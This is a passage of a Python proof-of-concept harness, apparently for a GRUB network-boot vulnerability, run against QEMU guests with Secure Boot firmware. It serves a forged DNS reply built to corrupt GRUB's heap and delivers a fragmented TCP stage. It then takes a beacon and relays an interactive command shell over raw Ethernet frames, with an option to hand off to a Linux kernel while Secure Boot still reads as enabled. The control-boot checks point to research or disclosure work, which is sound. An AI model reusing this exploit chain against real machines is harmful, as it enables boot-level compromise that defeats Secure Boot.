        raw.bind((args.interface, 0)); raw.setblocking(False)
        rf = args.ready_file; rf.parent.mkdir(parents=True, exist_ok=True)
        rf.write_text(json.dumps({
            "challenge": challenge, "profile": args.profile,
            "stage_sha256": profile.get("stage_sha256", sha256_bytes(stage)),
            "carrier_sha256": sha256_bytes(payload),
            "options_sha256": sha256_bytes(options),
            "grub_sha256": sha256_bytes(image),
            "mode": args.mode,
        }, sort_keys=True) + "\n")
        chall_file = rf.parent / "challenge.txt"
        chall_file.write_text(challenge)
        os.chmod(chall_file, 0o666)
        os.chmod(rf.parent, 0o777)
        queue_dir = rf.parent / "command-queue"
        queue_dir.mkdir(exist_ok=True)

        try:
            while not stop[0]:
                if args.mode == "positive":
                    for queued in sorted(queue_dir.glob("[0-9]*.json")):
                        try:
                            row = json.loads(queued.read_text())
                            if row.get("challenge") != challenge:
                                raise ProtocolError("foreign command session")
                            ctrl.queue(row["command"], row.get("exit", False),
                                       int(row["seq"]))
                            queued.unlink()
                        except (json.JSONDecodeError, KeyError, ValueError) as error:
                            raise ProtocolError(f"invalid command record: {error}") from error

                readable, _, _ = select.select((dns, raw), (), (), 0.5)
                if dns in readable:
                    try: query, peer = dns.recvfrom(4096)
                    except BlockingIOError: query, peer = (b"", ("", 0))
                    parsed = parse_dns_query(query)
                    if parsed and peer[0] == args.target_ip:
                        txid, qname = parsed
                        if dns_count == 0:
                            print(f"DNS_QUERY qname={qname}", flush=True)
                        trigger = args.mode == "positive" and dns_count == 0
                        pkt = dns_reply(txid, trigger, args.server_ip,
                                        int(profile["forged_cells"], 0),
                                        int(profile["alloc_magic"], 0))
                        if args.output and dns_count == 0:
                            (Path(args.output) / "dns-response.bin").write_bytes(pkt)
                        dns.sendto(pkt, peer); dns_count += 1
                if raw not in readable: continue
                try: frame = raw.recv(2048)
                except BlockingIOError: continue
                if len(frame) < 14: continue
                if frame[6:12] != target_mac:
                    inbound.append(frame)
                    if len(inbound) > 4096: inbound.pop(0)
                if frame[12:14] == BEACON_ETHERTYPE:
                    vals, reasons = validate_beacon(frame, target_mac, stage_sent, inbound)
                    if reasons:
                        stats["protocol_errors"].append("beacon:" + ",".join(reasons))
                    elif beacon_seen:
                        stats["protocol_errors"].append("duplicate beacon")
                    else:
                        counter, tag = vals; beacon_seen = True; ctrl.beacon()
                        print(f"BEACON counter={counter:016x} tag={tag:016x}", flush=True)
                    continue
                if frame[12:14] == OUTPUT_ETHERTYPE and frame[6:12] == target_mac:
                    if len(frame) < 22:
                        stats["protocol_errors"].append("short output frame")
                        continue
                    data = frame[14:]
                    session, seq, length = struct.unpack_from("<IBB", data)
                    if (session != struct.unpack_from("<I", expected_session)[0] or
                            data[6:8] != expected_session[6:8]):
                        stats["protocol_errors"].append("foreign output session")
                        continue
                    if seq != stats["expected_seq"]:
                        stats["protocol_errors"].append(
                            f"output sequence {seq}, expected {stats['expected_seq']}")
                        continue
                    if length > 38 or 8 + length > len(data):
                        stats["protocol_errors"].append("invalid output length")
                        continue
                    stats["expected_seq"] = (seq + 1) & 0xff
                    stats["frame_count"] += 1; stats["seen"] = True
                    stats["total_bytes"] += length
                    stats["max_seq"] = seq
                    if stats["out_fh"]:
                        stats["out_fh"].write(data[8:8+length])
                        stats["out_fh"].flush()
                    continue
                tcp = parse_target_tcp(frame, target_mac, args.target_ip)
                if not tcp or tcp["destination_port"] != 80: continue
                if tcp["flags"] & 0x02:
                    first = not stage_sent
                    if first:
                        replies = fragmented_tcp_response(
                            frame, SERVER_SEQUENCE,
                            (tcp["sequence"] + 1) & 0xFFFFFFFF, 0x12,
                            options, payload)
                        for reply in replies: raw.send(reply)
                        stage_sent = True
                        print("CARRIER_SENT", flush=True)
                    else:
                        raw.send(tcp_response(frame, SERVER_SEQUENCE,
                                              (tcp["sequence"] + 1) & 0xFFFFFFFF,
                                              0x12, b"\x01" * 4))
                if tcp["payload"].startswith(b"GET "):
                    try: path = tcp["payload"].split(b" ", 2)[1].decode("ascii")
                    except (IndexError, UnicodeDecodeError): path = ""
                    positive = args.mode == "positive" and beacon_seen
                    body = shell_body(path, challenge, positive, ctrl)
                    reply = tcp_response(frame, tcp["acknowledgement"],
                                         (tcp["sequence"]+tcp["payload_length"]) & 0xFFFFFFFF,
                                         0x19, payload=http_packet(body))
                    raw.send(reply)
                    continue
                if tcp["flags"] & 0x01:
                    raw.send(tcp_response(frame, tcp["acknowledgement"],
                                          (tcp["sequence"]+1) & 0xFFFFFFFF, 0x10))
        finally:
            if out_fh:
                out_fh.close()
            (rf.parent / "server-result.json").write_text(json.dumps({
                "beacon": beacon_seen,
                "output_frames": stats["frame_count"],
                "output_bytes": stats["total_bytes"],
                "max_seq": stats["max_seq"],
                "protocol_errors": stats["protocol_errors"],
            }, indent=2, sort_keys=True) + "\n")



def resolve_assets(args):
    assets = Path(args.assets) if hasattr(args, 'assets') and args.assets else None
    load_profile(args.profile)
    resolved = {}

    cfg = {
        "ubuntu-ovmf": {
            "firmware": "OVMF_CODE_4M.secboot.fd.ubuntu",
            "vars": "OVMF_VARS_4M.ms.fd.ubuntu",
            "grub": "grubnetx64.efi.signed.ubuntu",
            "shim": "shimx64.efi.signed.latest.ubuntu",
            "mm": "mmx64.efi.ubuntu",
        },
        "pve-edk2": {
            "firmware": "OVMF_CODE_4M.secboot.fd.pve",
            "vars": "OVMF_VARS_4M.ms.fd.pve",
            "grub": "grubnetx64.efi.signed.pve",
            "shim": "shimx64.efi.signed.latest.ubuntu",
            "mm": "mmx64.efi.ubuntu",
        },
    }
    prefix = "pve-edk2" if "pve" in args.profile else "ubuntu-ovmf"
    names = cfg[prefix]

    for key, attr in (("grub","grub"), ("firmware","firmware"), ("vars","vars"),
                       ("shim","shim"), ("mm","mm")):
        val = getattr(args, attr, None)
        if val is not None:
            resolved[key] = val
        elif assets:
            resolved[key] = assets / names[key]
        else:
            raise ProtocolError(f"--{attr} or --assets required")

    return resolved


def add_server_arguments(parser):
    for name in ("--profile", "--interface", "--server-ip", "--target-ip",
                 "--target-mac"):
        parser.add_argument(name, required=True)
    for name in ("--grub", "--firmware"):
        parser.add_argument(name, type=Path, required=True)
    parser.add_argument("--mode", choices=("positive", "control"), required=True)
    parser.add_argument("--os-handoff", action="store_true", default=False)
    parser.add_argument("--ready-file", type=Path, required=True)
    parser.add_argument("--output", type=Path, default=None)


def parse_server_cli(argv):
    parser = argparse.ArgumentParser(prog="grub2boot.py _serve")
    add_server_arguments(parser)
    args = parser.parse_args(argv)
    args.cmd = "_serve"
    return args


def run_demo(args):
    profile = EMBEDDED[DEFAULT_PROFILE]
    assets = args.assets.resolve()
    verify_prepared_assets(assets, profile)
    for program in ("ip", "iptables", "tcpdump", "qemu-system-x86_64"):
        if shutil.which(program) is None:
            raise ProtocolError(f"missing program: {program}")
    version = subprocess.check_output(["qemu-system-x86_64", "--version"], text=True).splitlines()[0]
    if f"version {profile['qemu_version']}" not in version:
        raise ProtocolError(f"QEMU version mismatch: {version}")
    output = args.output
    if output is None:
        stamp = time.strftime("%Y%m%d-%H%M%S", time.gmtime())
        output = Path.cwd() / "runs" / f"{stamp}-{secrets.token_hex(3)}"
    output = output.resolve()
    if output.exists():
        raise ProtocolError(f"output directory already exists: {output}")
    output.mkdir(parents=True, exist_ok=False)
    script_hash = sha256_file(Path(__file__))
    print(f"profile: {DEFAULT_PROFILE}", flush=True)
    print(f"signed GRUB: {profile['grub_sha256']}", flush=True)
    print(f"run: {output}", flush=True)
    common = ["--profile", DEFAULT_PROFILE, "--assets", str(assets)]
    phases = (("initial-control", "control"),
              ("active", "shell"),
              ("succeeding-control", "control"))
    results = {}
    for name, command in phases:
        if name == "active" and results.get("initial-control", {}).get("exit_code") != 0:
            break
        target = output / name
        argv = [sys.executable, str(Path(__file__).resolve()), command,
                *common, "--output", str(target), "--demo-child"]
        if args.vnc is not None and name == "active":
            argv.extend(("--vnc", str(args.vnc)))
        if command == "shell":
            argv.extend(("--os-handoff", "--kernel", str(assets / "vmlinuz"),
                         "--initrd", str(assets / "initrd.img"),
                         "--max-seconds", str(args.max_seconds)))
            for value in args.command:
                argv.extend(("--command", value))
        print(f"phase: {colorize(name, '1;36')}", flush=True)
        previous_handler = signal.getsignal(signal.SIGINT)
        signal.signal(signal.SIGINT, lambda *_: print("\nwaiting for current phase to finish", file=sys.stderr))
        try:
            completed = subprocess.run(argv, check=False)
        finally:
            signal.signal(signal.SIGINT, previous_handler)
        row = {"exit_code": completed.returncode}
        result_file = target / "result.json"
        if result_file.is_file():
            row.update(json.loads(result_file.read_text()))
        results[name] = row
        passed = completed.returncode == 0
        print(f"{name}: {colorize('PASS' if passed else 'FAIL', '1;32' if passed else '1;31')}",
              flush=True)
        if name == "initial-control" and completed.returncode != 0:
            break
    valid = all(results.get(name, {}).get("exit_code") == 0 for name, _ in phases)
    (output / "demo-result.json").write_text(json.dumps({
        "profile": DEFAULT_PROFILE, "grub_sha256": profile["grub_sha256"],
        "script_sha256": script_hash, "passed": valid, "phases": results,
    }, indent=2, sort_keys=True) + "\n")
    verdict = "PASS" if valid else "FAIL"
    print(f"demo: {colorize(verdict, '1;32' if valid else '1;31')}", flush=True)
    print(f"result: {output / 'demo-result.json'}", flush=True)
    for label, name in (("packet capture", "epoch.pcap"),
                        ("network output", "reconstructed.txt"),
                        ("target serial", "serial.log")):
        path = output / "active" / name
        if path.is_file():
            print(f"{label}: {path}", flush=True)
    return 0 if valid else 1


def cli(argv=None):
    p = argparse.ArgumentParser()
    sp = p.add_subparsers(dest="cmd", required=True)

    prep = sp.add_parser("prepare", help="download and verify Ubuntu profile assets")
    prep.add_argument("--profile", default=DEFAULT_PROFILE,
                      choices=(DEFAULT_PROFILE, "x86-b457801e-ubuntu-ovmf-tcg-512m"))
    prep.add_argument("--assets", type=Path, default=Path("assets"))

    demo = sp.add_parser("demo", help="control boot, interactive shell with Linux handoff, control boot")
    demo.add_argument("--assets", type=Path, default=Path("assets"))
    demo.add_argument("--output", type=Path)
    demo.add_argument("--command", action="append", default=[])
    demo.add_argument("--max-seconds", type=float, default=120)

    pp = sp.add_parser("profiles", help="list supported profiles")

    vp = sp.add_parser("verify", help="validate assets without running QEMU")
    vp.add_argument("--profile", required=True)
    vp.add_argument("--assets", type=Path, help="asset directory")
    for a in ("--grub","--firmware","--vars","--shim","--mm"):
        vp.add_argument(a, type=Path)

    sh = sp.add_parser("shell", help="interactive or batch command shell")
    sh.add_argument("--profile", required=True)
    sh.add_argument("--assets", type=Path, help="asset directory")
    for a in ("--grub","--firmware","--vars","--shim","--mm"):
        sh.add_argument(a, type=Path)
    sh.add_argument("--os-handoff", action="store_true", default=False)
    sh.add_argument("--kernel", type=Path, default=None)
    sh.add_argument("--initrd", type=Path, default=None)
    sh.add_argument("--command", action="append", dest="commands", default=[])
    sh.add_argument("--commands-file", type=Path, default=None)
    sh.add_argument("--output", type=Path, required=True)
    sh.add_argument("--qemu-bin", default="qemu-system-x86_64")
    sh.add_argument("--server-ip", default="192.0.2.1")
    sh.add_argument("--target-ip", default="192.0.2.2")
    sh.add_argument("--target-mac", default="52:54:00:12:34:56")
    sh.add_argument("--max-seconds", type=float, default=90)

    cp = sp.add_parser("control", help="control boot that does not trigger the bug")
    cp.add_argument("--profile", required=True)
    cp.add_argument("--assets", type=Path, help="asset directory")
    for a in ("--grub","--firmware","--vars","--shim","--mm"):
        cp.add_argument(a, type=Path)
    cp.add_argument("--output", type=Path, required=True)
    cp.add_argument("--qemu-bin", default="qemu-system-x86_64")
    cp.add_argument("--server-ip", default="192.0.2.1")
    cp.add_argument("--target-ip", default="192.0.2.2")
    cp.add_argument("--target-mac", default="52:54:00:12:34:56")
    cp.add_argument("--max-seconds", type=float, default=30)

    for command in (demo, sh, cp):
        command.add_argument("--vnc", type=int, metavar="PORT",
                             help="show the QEMU display on localhost TCP PORT")
    for command in (sh, cp):
        command.add_argument("--demo-child", action="store_true", help=argparse.SUPPRESS)

    return p.parse_args(argv)


def main(argv=None):
    raw = list(sys.argv[1:] if argv is None else argv)
    if not raw:
        raw = ["--help"]
    args = parse_server_cli(raw[1:]) if raw[:1] == ["_serve"] else cli(raw)

    port = getattr(args, "vnc", None)
    if port is not None:
        if not 5900 <= port <= 65535:
            raise ProtocolError("VNC port must be between 5900 and 65535")
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
            probe.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                probe.bind(("127.0.0.1", port))
            except OSError as error:
                raise ProtocolError(f"VNC port unavailable: {port}: {error}") from error

    if args.cmd == "profiles":
        for pid, pf in EMBEDDED.items():
            print(f"  {pid}")
            print(f"    accelerator: {pf['accelerator']}, machine: {pf['machine']}, "
                  f"memory: {pf['memory_mib']} MiB, nic: {pf['nic']}")
            print(f"    qemu: {pf['qemu_version']}")
            for label, key in (("grub", "grub_sha256"),
                               ("firmware", "ovmf_code_sha256"),
                               ("vars", "ovmf_vars_sha256"),
                               ("shim", "shim_sha256"),
                               ("mm", "mm_sha256")):
                print(f"    {label} sha256: {pf[key]}")
        return 0

    if args.cmd == "verify":
        assets = resolve_assets(args)
        profile = load_profile(args.profile)
        errors = []
        for key, path in assets.items():
            if not Path(path).exists():
                errors.append(f"{key} not found: {path}")
                continue
            h = sha256_file(path)
            expected = {"grub": "grub_sha256", "firmware": "ovmf_code_sha256",
                        "vars": "ovmf_vars_sha256", "shim": "shim_sha256",
                        "mm": "mm_sha256"}.get(key)
            if expected and h != profile[expected]:
                errors.append(f"{key} hash mismatch: got {h[:16]}, expected {profile[expected][:16]}")
        if errors:
            for e in errors: print(f"error: {e}", file=sys.stderr)
            return 1
        try:
            ipaddress.ip_address(args.server_ip) if hasattr(args,'server_ip') else None
            ipaddress.ip_address(args.target_ip) if hasattr(args,'target_ip') else None
        except ValueError as e:
            print(f"error: {e}", file=sys.stderr)
            return 1
        print("all assets verified")
        return 0

    if args.cmd == "prepare":
        if os.geteuid() == 0 and os.environ.get("SUDO_UID") and os.environ.get("SUDO_GID"):
            uid = int(os.environ["SUDO_UID"])
            gid = int(os.environ["SUDO_GID"])
            if uid:
                os.initgroups(pwd.getpwuid(uid).pw_name, gid)
                os.setgid(gid)
                os.setuid(uid)
        prepare_assets(args.assets, args.profile)
        return 0

    if os.geteuid() != 0:
        print("error: root required", file=sys.stderr)
        return 1

    if args.cmd == "demo":
        return run_demo(args)

    if args.cmd == "_serve":
        ipaddress.ip_address(args.server_ip); ipaddress.ip_address(args.target_ip)
        profile = load_profile(args.profile)
        verify_profile(profile, args.grub, args.firmware,
                       profile["accelerator"], profile["machine"],
                       profile["memory_mib"], profile["nic"])
        serve(args, profile); return 0

    if args.cmd not in ("shell", "control"):
        print("error: unknown command", file=sys.stderr); return 1
    profile = load_profile(args.profile)

    resolved = resolve_assets(args)
    for key, path in resolved.items():
        setattr(args, key, Path(path))
    args.vars_template = args.vars

    if "pve" in args.profile and profile["accelerator"] != "kvm":
        print("error: PVE/KVM requires KVM accelerator, refusing TCG fallback", file=sys.stderr)
        return 1
    try:
        verify_profile(profile, args.grub, args.firmware,
                       profile["accelerator"], profile["machine"],
                       profile["memory_mib"], profile["nic"])
    except ProtocolError as e:
        print(f"profile error: {e}", file=sys.stderr); return 1
    verify_assets(profile, args)

    if getattr(args, "os_handoff", False):
        for name in ("kernel", "initrd"):
            path = getattr(args, name, None)
            if path is None:
                raise ProtocolError(f"--os-handoff requires --{name}")
            if not path.is_file():
                raise ProtocolError(f"{name} not found: {path}")
    if getattr(args, "commands_file", None) is not None:
        if not args.commands_file.is_file():
            raise ProtocolError(f"commands file not found: {args.commands_file}")

    args.output.mkdir(parents=True, exist_ok=False)

    if args.cmd == "control":
        ctx = run_control(args, profile)
    else:
        commands = list(getattr(args, 'commands', []))
        if hasattr(args, 'commands_file') and args.commands_file:
            commands.extend(ln.strip() for ln in args.commands_file.read_text().split("\n") if ln.strip())
        interactive = len(commands) == 0
        args.commands = commands
        if not interactive and not args.commands:
            print("error: --command or interactive input required", file=sys.stderr)
            return 1
        ctx = run_shell(args, profile, interactive=interactive)

    rd = ctx.result_data
    rd.update(ctx.result())
    (ctx.epoch / "result.json").write_text(json.dumps(rd, indent=2, sort_keys=True) + "\n")
    (ctx.epoch / "profile.json").write_text(json.dumps({
        "profile": args.profile, "accelerator": profile["accelerator"],
        "machine": profile["machine"], "memory_mib": profile["memory_mib"],
    }) + "\n")

    errors = rd.get("protocol_errors", [])
    evidence_ok = (not rd.get("server_result_missing", False) and
                   rd.get("capture_present", False))
    if args.cmd == "control":
        ok = (evidence_ok and rd.get("result") == "complete" and
              not rd.get("beacon", False) and
              rd.get("output_frames", 0) == 0 and
              rd.get("control_proofs", False) and
              rd.get("channel_end", False) and
              not rd.get("exception", False) and not errors)
    else:
        ok = (evidence_ok and rd.get("beacon", False) and
              rd.get("output_frames", 0) > 0 and
              rd.get("http_ok", False) and rd.get("shell_init", False) and
              rd.get("exit", False) and not rd.get("exception", False) and
              not errors)
        if getattr(args, "os_handoff", False):
            ok = (ok and rd.get("result") == "handoff" and
                  rd.get("linux_version", False) and
                  rd.get("kernel_session", False) and
                  rd.get("secure_boot", False) and
                  rd.get("init_session", False))
        else:
            ok = ok and rd.get("result") == "complete" and rd.get("channel_end", False)
    if not args.demo_child:
        print(json.dumps({k: v for k, v in rd.items()
                          if k in ("result", "beacon", "output_frames", "exception",
                                   "reconstructed_bytes", "http_ok", "shell_init",
                                   "channel_end", "linux_version", "kernel_session",
                                   "secure_boot", "init_session", "protocol_errors", "control_proofs",
                                   "capture_present", "server_result_missing")},
                         indent=2))
    return 0 if ok else 1


if __name__ == "__main__":
    try: raise SystemExit(main())
    except KeyboardInterrupt:
        print("interrupted", file=sys.stderr); raise SystemExit(130)
    except (ProtocolError, OSError, ValueError, KeyError, struct.error,
            subprocess.SubprocessError) as e:
        print(colorize(str(e), "1;31", sys.stderr), file=sys.stderr); raise SystemExit(1)
